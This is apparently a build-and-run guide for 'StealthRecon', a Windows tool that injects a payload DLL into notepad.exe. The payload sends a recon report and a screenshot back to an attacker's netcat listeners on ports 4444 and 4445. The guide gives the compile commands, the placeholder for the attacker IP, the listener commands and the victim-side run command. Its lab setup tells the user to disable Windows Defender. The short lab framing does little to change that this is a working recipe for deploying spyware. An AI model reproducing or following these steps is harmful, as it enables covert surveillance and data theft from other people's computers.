# Build Guide

## Prerequisites
- Windows 10/11 x64
- MinGW: `x86_64-w64-mingw32-g++`
- Netcat (attacker machine)
- Administrator privileges (victim machine)

## Compile Injector
```bash
x86_64-w64-mingw32-g++ -o StealthRecon.exe src/Injector/main.cpp -lkernel32 -std=c++17
```

## Compile Payload DLL
Edit attacker IP in `project.cpp` first:
```cpp
ReconOrchestrator() : r1("YOUR_IP", 4444), r2("YOUR_IP", 4445) {}
```
Then compile:
```bash
x86_64-w64-mingw32-g++ -shared -o project.dll src/Payload/project.cpp -lws2_32 -lgdi32 -ladvapi32 -lgdiplus -std=c++17
```

## Run
```bash
# Attacker — start listeners:
nc -lvnp 4444 > report.txt
nc -lvnp 4445 > screenshot.bmp

# Victim — run as Administrator:
.\StealthRecon.exe --target notepad.exe
```

## Lab Setup
- Disable Windows Defender on victim VM before running
- Both machines must be on the same LAN
- Place project.dll at: C:\Users\Public\project.dll
